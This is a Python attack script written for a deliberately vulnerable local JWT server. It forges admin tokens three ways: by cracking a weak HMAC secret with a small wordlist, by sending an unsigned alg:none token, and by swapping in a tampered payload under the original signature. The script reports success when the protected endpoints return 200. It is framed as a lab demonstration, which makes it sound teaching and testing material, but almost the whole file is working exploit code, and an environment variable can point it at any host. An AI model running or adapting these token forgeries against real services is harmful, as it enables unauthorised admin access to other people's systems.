# Attack script for the deliberately-vulnerable JWT server (Server.js).
# Demonstrates three server-side JWT vulnerabilities. Stdlib only.
#   VULN 1 (/account): weak secret  -> crack it offline, forge a valid admin token
#   VULN 2 (/admin):   alg:none      -> send an unsigned admin token
#   VULN 3 (/profile): decode-no-verify -> tamper the payload, keep the signature
#
# Usage: start the server (node Server.js), then:  python Script.py
# Target another host/port with:  TARGET=http://localhost:3999 python Script.py

import base64, hashlib, hmac, json, os, urllib.request, urllib.error

BASE = os.environ.get("TARGET", "http://localhost:3000")
WORDLIST = ["secret", "password", "admin", "changeme", "key", "jwt", "mysecretkey"]

# JWT Helpers
def b64u(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=")

def enc(obj):
    return b64u(json.dumps(obj, separators=(",", ":")).encode())

def sign(signing_input, key):
    return b64u(hmac.new(key.encode(), signing_input, hashlib.sha256).digest())

def make_jwt(payload, key, alg="HS256"):
    signing_input = enc({"alg": alg, "typ": "JWT"}) + b"." + enc(payload)
    sig = b"" if alg == "none" else sign(signing_input, key)
    return (signing_input + b"." + sig).decode()


# HTTP Helpers
def get(path, token):
    req = urllib.request.Request(BASE + path, headers={"Authorization": "Bearer " + token})
    try:
        with urllib.request.urlopen(req) as r:
            return r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()

def login():
    #python obj --> json-formatted string --> bytes
    data = json.dumps({"username": "admin", "password": "password123"}).encode()
    
    #req body
    req = urllib.request.Request(BASE + "/login", data=data,
                                 headers={"Content-Type": "application/json"})
    
    #pulls out token
    with urllib.request.urlopen(req) as r:
        return json.loads(r.read())["token"]


# vulnerability 1
def attack_weak_secret(captured_token):
    header_b, body_b, sig_b = captured_token.split(".")
    signing_input = (header_b + "." + body_b).encode()
    key = next((w for w in WORDLIST if sign(signing_input, w).decode() == sig_b), None)
    if not key:
        return None, "secret not in wordlist"
    forged = make_jwt({"user": "attacker", "role": "admin"}, key)
    return get("/account", forged) + (key,)


# vulnerability 2
def attack_alg_none():
    forged = make_jwt({"user": "attacker", "role": "admin"}, "", alg="none")
    return get("/admin", forged)


# vulnerability 3
def attack_tamper(captured_token):
    parts = captured_token.split(".")
    parts[1] = enc({"user": "attacker", "role": "admin"}).decode()
    return get("/profile", ".".join(parts))


def main():
    token = login()  # a legit user token the attacker has sniffed
    ok = True

    status, body, key = attack_weak_secret(token)
    print(f"[VULN 1] cracked secret = {key!r} -> /account {status}: {body}")
    ok &= status == 200

    status, body = attack_alg_none()
    print(f"[VULN 2] alg:none        -> /admin   {status}: {body}")
    ok &= status == 200

    status, body = attack_tamper(token)
    print(f"[VULN 3] tampered payload -> /profile {status}: {body}")
    ok &= status == 200

    print("\nAll three attacks succeeded." if ok else "\nSome attack FAILED.")
    raise SystemExit(0 if ok else 1)


if __name__ == "__main__":
    main()
